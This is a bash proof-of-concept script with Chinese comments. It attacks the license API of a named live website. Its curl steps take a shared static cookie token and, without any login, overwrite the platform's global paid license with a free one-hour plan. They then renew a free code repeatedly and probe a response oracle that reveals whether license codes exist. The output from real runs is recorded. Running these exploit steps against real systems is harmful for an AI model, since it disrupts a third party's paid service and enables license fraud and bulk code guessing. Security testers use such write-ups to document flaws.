#!/usr/bin/env bash
# Zenith 飞投 — /api/license action=local_activate 未登录鉴权缺失：
#   未授权覆盖平台全局授权状态 + 免费卡密无限续期 + 卡密存在性 oracle
# 前置阅读（同族条目，勿重复造轮子）：
#   [593] zenith-feitou-static-tk-cookie-unauth-api —— 共享静态 tk 的获取与读面验证（本条目前置：tk 现取）
#   [599] zenith-feitou-unauth-write-control-chain-and-manage-oracle —— 写鉴权不一致矩阵（module/betset/priority/tg-proxy），本条目补 license 写面
# 本条目新增：
#   ① POST /api/license {action:"local_activate"} 不校验用户登录态，仅凭全站共享静态 tk 即可调用 → 写全局授权状态
#   ② 同一免费卡密可无限次重复激活续期（无一人一码/次数上限 —— 与注册卡密「一人一码」形成对照）
#   ③ 假卡密固定回显 {"ok":false,"error":"卡密不存在"}，与真卡密 {"ok":true,...} 可区分 → 卡密存在性 oracle
# ⚠ 业务影响：local_activate 会把平台全局授权从付费档（如 plan=month/剩余 N 天）覆盖为 free/1 小时；
#   实测后需按业务方流程用原卡密恢复（原 code/expire_at 见步骤 [1] 基线）。

TARGET="${1:-https://jnd28.online}"
FREE_CODE="TGFT-2026-NBTG-NBTG-6666"   # 首页内置公开免费卡密（页面公开展示，非泄密凭据）

echo "== [0] 取共享静态 tk（现取现用，勿硬编码旧值，令牌可能轮换；获取细节见 [593]）"
HEADERS=$(curl -sk --noproxy '*' -D - -o /dev/null "$TARGET/")
TK=$(echo "$HEADERS" | grep -io 'tk=[^;]*' | head -1 | cut -d= -f2)
[ -z "$TK" ] && { echo "[!] 未取到 tk：CDN/反代可能剥离 Set-Cookie，加随机 query 穿缓存重试"; exit 1; }
echo "[+] tk 已现场提取（不回显明文）；URL ?k= 与 Cookie tk 用同一值"

echo "== [1] 基线：激活前读授权状态（记录 plan / code / expire_at 用于对照与恢复）"
curl -sk --noproxy '*' -H "Cookie: tk=$TK" "$TARGET/api/license/state?k=$TK"; echo
# 实测基线（脱敏）：{"ok":true,"code":"TGFT-0va0-****-xGjj","expire_at":1796059120.1,"plan":"month","device":"DEV-7625****22CE"}

echo "== [2] 未登录激活免费卡密（仅 Cookie: tk，无任何用户登录态）"
curl -sk --noproxy '*' -X POST "$TARGET/api/license?k=$TK" -H "Cookie: tk=$TK" \
  -H 'Content-Type: application/json' \
  -d "{\"action\":\"local_activate\",\"code\":\"$FREE_CODE\"}"; echo
# 预期: {"ok":true,"expire_at":<now+3600>,"secs":3600,"free":true,"bound":false,"code":"TGFT-2026-NBTG-NBTG-6666"}
# 实测: {"ok":true,"expire_at":1793788555.9,"secs":3600,"free":true,"bound":false,"code":"TGFT-2026-NBTG-NBTG-6666"}

echo "== [3] 回读对照：授权是否被真实覆盖（plan 应由 month 变 free，code 变为激活的卡密）"
curl -sk --noproxy '*' -H "Cookie: tk=$TK" "$TARGET/api/license/state?k=$TK"; echo
# 实测: {"ok":true,"code":"TGFT-2026-NBTG-NBTG-6666","expire_at":1793788555.9,"secs_left":3437,"plan":"free","device":"DEV-7625****22CE"}

echo "== [4] 无限续期验证：同一免费卡密重复激活，expire_at 应递增"
curl -sk --noproxy '*' -X POST "$TARGET/api/license?k=$TK" -H "Cookie: tk=$TK" \
  -H 'Content-Type: application/json' \
  -d "{\"action\":\"local_activate\",\"code\":\"$FREE_CODE\"}"; echo
# 实测重复调用 → {"ok":true,"expire_at":1793788725.4,"secs":3600,"free":true,"bound":false}；state 回读 secs_left=3592（比上次更晚到期）

echo "== [5] 卡密存在性 oracle：假卡密回显与真卡密不同"
curl -sk --noproxy '*' -X POST "$TARGET/api/license?k=$TK" -H "Cookie: tk=$TK" \
  -H 'Content-Type: application/json' \
  -d '{"action":"local_activate","code":"TGFT-AAAA-BBBB-CCCC-DDDD"}'; echo
# 预期: {"ok":false,"error":"卡密不存在"}  ← 与真卡密 ok:true 可区分，可批量探测卡密字典
# ⚠ 批量探测属高噪声动作，仅限授权范围内、限速进行。

echo "== 判据（三条同时成立才判定）"
echo "  a) 无用户登录态（仅静态 tk）local_activate 返回 ok:true → 未登录鉴权缺失"
echo "  b) state 前后对照 plan/code/expire_at 真实变化 → 全局授权状态被覆盖（非会话内假象）"
echo "  c) 同码重复激活 expire_at 递增 → 无限续期（无一人一码/次数限制）"

echo "== 失败常见原因"
echo "  - tk 未带或已轮换 → 必须 GET / 现取 Set-Cookie；URL ?k= 与 Cookie tk 用同一值"
echo "  - 回 {\"ok\":false,\"error\":\"卡密不存在\"} → 卡密值不对（注意：这本身是存在性 oracle，别把探测回显误判成利用失败）"
echo "  - 回卡密格式类错误 → 检查字段名为 code、值为 TGFT-XXXX-XXXX-XXXX-XXXX 格式"
echo "  - CDN 缓存剥离 Set-Cookie / 缓存旧响应 → -D - 看原始头，加随机 query 穿缓存"
echo "  - ⚠ 激活会覆盖平台付费授权（month→free/1h），测后按业务方流程用原卡密恢复（原值见步骤 [1] 基线）"